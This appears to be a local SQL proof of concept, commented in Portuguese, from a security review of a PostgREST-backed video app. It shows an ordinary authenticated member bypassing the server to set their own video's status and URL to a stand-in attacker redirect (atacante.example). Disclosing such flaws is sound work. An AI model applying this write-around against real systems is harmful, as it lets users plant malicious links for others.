-- PoC local (banco de teste, nada em produção): um membro comum, com o próprio token,
-- grava o endereço que quiser no próprio vídeo da Venice direto pelo PostgREST.
insert into auth.users (id, email) values ('00000000-0000-0000-0000-0000000000b1', 'bia@estudio.local');
insert into public.estudio_membros (user_id, nome, limite_dia) values ('00000000-0000-0000-0000-0000000000b1', 'Bia', 10);
select set_config('request.jwt.claims', json_build_object('sub', '00000000-0000-0000-0000-0000000000b1', 'role', 'authenticated')::text, false);
set role authenticated;
-- 1) o pedido normal (o que o servidor faz em reservar())
insert into public.estudio_videos (texto, modo, modelo, resolucao, duracao, formato, provedor)
values ('teste', 'texto', 'wan-2-7-text-to-video', '720p', 5, '16:9', 'venice');
-- 2) o que o servidor nunca faz, mas o membro pode fazer direto (PATCH /rest/v1/estudio_videos)
update public.estudio_videos
   set tarefa = 'qualquer', status = 'succeeded', url = 'https://atacante.example/redireciona'
 where provedor = 'venice';
select provedor, tarefa, status, url from public.estudio_videos;
reset role;
